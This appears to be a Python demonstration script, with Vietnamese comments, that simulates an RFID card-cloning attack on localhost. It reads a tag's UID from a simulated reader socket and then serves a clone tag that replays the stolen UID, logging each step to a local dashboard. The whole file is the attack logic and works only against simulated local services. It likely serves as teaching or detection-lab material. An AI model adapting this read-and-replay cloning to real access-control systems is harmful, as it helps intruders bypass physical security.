#!/usr/bin/env python3
"""RFID Card Cloner — đọc UID thẻ gốc, tạo thẻ clone"""

import socket
import json
import time
import threading
import requests
from colorama import Fore, init

init(autoreset=True)

DASHBOARD_URL = 'http://127.0.0.1:8080/api/log'


def send_dashboard_log(event_type, level, message, uid=None, extra=None):
    try:
        payload = {
            'type': event_type,
            'level': level,
            'message': message,
            'uid': uid,
            'extra': extra or {},
            'timestamp': time.time()
        }
        requests.post(DASHBOARD_URL, json=payload, timeout=1)
    except Exception:
        pass


# ── Bước 1: Đọc UID từ thẻ gốc (eavesdrop) ──────────────────
def read_original_uid() -> str:
    s = socket.socket()
    s.settimeout(2)
    s.connect(('127.0.0.1', 6001))
    s.send(json.dumps({'cmd': 'QUERY'}).encode())
    resp = json.loads(s.recv(512))
    s.close()
    return resp.get('uid', '')


# ── Bước 2: Khởi động thẻ clone với UID đánh cắp ──────────
class CloneTag:
    def __init__(self, cloned_uid: str, port: int = 6003):
        self.uid = cloned_uid
        self.port = port
        self.srv = socket.socket()
        self.srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.srv.bind(('127.0.0.1', port))
        self.srv.listen(5)

        print(f'{Fore.RED}[CLONE TAG] Running on port {port}')
        print(f'{Fore.RED}[CLONE TAG] Broadcasting STOLEN UID={cloned_uid}')

        send_dashboard_log(
            event_type='clone_created',
            level='warning',
            message=f'RFID CLONE TAG created with stolen UID={cloned_uid}',
            uid=cloned_uid,
            extra={
                'clone_port': port,
                'tag_type': 'EM4100_CLONE'
            }
        )

    def handle(self, conn, addr):
        try:
            while True:
                data = conn.recv(256)
                if not data:
                    break

                req = json.loads(data.decode())

                if req.get('cmd') == 'QUERY':
                    # Phát UID clone y hệt thẻ gốc
                    resp = {
                        'status': 'TAG_PRESENT',
                        'uid': self.uid,
                        'type': 'EM4100_CLONE',
                        'rssi': -38
                    }

                    send_dashboard_log(
                        event_type='clone_used',
                        level='warning',
                        message=f'RFID CLONE TAG used by reader {addr}, UID={self.uid}',
                        uid=self.uid,
                        extra={
                            'client_addr': str(addr),
                            'cmd': req.get('cmd'),
                            'tag_type': 'EM4100_CLONE',
                            'rssi': -38
                        }
                    )

                    conn.send(json.dumps(resp).encode() + b'\n')

        finally:
            conn.close()

    def run(self):
        while True:
            c, a = self.srv.accept()
            threading.Thread(target=self.handle, args=(c, a), daemon=True).start()


print('[*] Step 1: Reading original card UID...')

send_dashboard_log(
    event_type='clone_created',
    level='warning',
    message='RFID cloning process started: reading original card UID',
    extra={
        'target_host': '127.0.0.1',
        'target_port': 6001
    }
)

original_uid = read_original_uid()

print(f'[*] Captured UID: {original_uid}')

send_dashboard_log(
    event_type='uid_captured',
    level='warning',
    message=f'RFID UID captured for cloning: UID={original_uid}',
    uid=original_uid,
    extra={
        'attack': 'rfid_cloning'
    }
)

print('[*] Step 2: Starting clone tag...')
CloneTag(original_uid).run()
